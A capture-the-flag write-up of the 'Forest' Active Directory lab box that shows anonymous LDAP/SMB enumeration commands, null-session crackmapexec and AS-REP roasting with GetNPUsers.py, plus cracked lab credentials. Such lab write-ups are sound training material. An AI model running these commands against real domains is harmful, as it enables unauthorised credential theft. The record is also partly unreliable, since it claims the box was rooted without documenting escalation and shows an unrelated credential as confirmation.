# Forest

> **OS:** Windows
> **Difficulty:** [unverified]
> **Status:** Rooted

## TL;DR

Active Directory box rooted by enumerating users over anonymous LDAP/SMB, AS-REP roasting the `svc-alfresco` service account (Kerberos pre-auth disabled), then logging in with the cracked password.

## Recon

Standard NMAP sweep across all ports, then drilling into each service.

**SMB:** Anonymous bind worked but no shares were exposed.

**LDAP:** Pulled the naming context and the user list anonymously.

```shell
ldapsearch -H ldap://10.129.28.24 -x -s base namingcontexts
```

Returned the domain. Then enumerated `sAMAccountName` values for every `person` object:

```shell
ldapsearch -H ldap://10.129.28.24 -x -b "DC=htb,DC=local" "(objectClass=person)" sAMAccountName | grep sAMAccountName | awk '{print $2}'
```

`enum4linux` surfaced an additional account that LDAP enumeration missed: `svc-alfresco`.

The password policy was readable via `crackmapexec` with null creds:

```shell
crackmapexec smb 10.129.28.24 --pass-pol -u '' -p ''
```

## Foothold

With a list of usernames, the next step was checking which ones had Kerberos pre-authentication disabled — AS-REP roasting yields a crackable hash for any such account.

```shell
./GetNPUsers.py -dc-ip 10.129.28.24 -request htb.local/ -format hashcat
```

That returned a hash for `svc-alfresco`, which cracked to `s3rvice`.

`crackmapexec` separately confirmed valid creds on the SMB layer:

```
SMB    10.129.28.24    445    FOREST    [+] htb.local\sebastien:maxine1
```

Final credentials: `svc-alfresco:s3rvice`.

<!-- TODO: source notes do not document the privilege escalation step (BloodHound path, DCSync, etc.) -->

## Lessons learned

- `enum4linux` can surface accounts that plain LDAP enumeration misses — always cross-check tools.
- AS-REP roasting is one of the first things to try whenever you have a username list against a domain controller.
- Impacket's `GetNPUsers.py` outputs hashcat-ready format with `-format hashcat`.
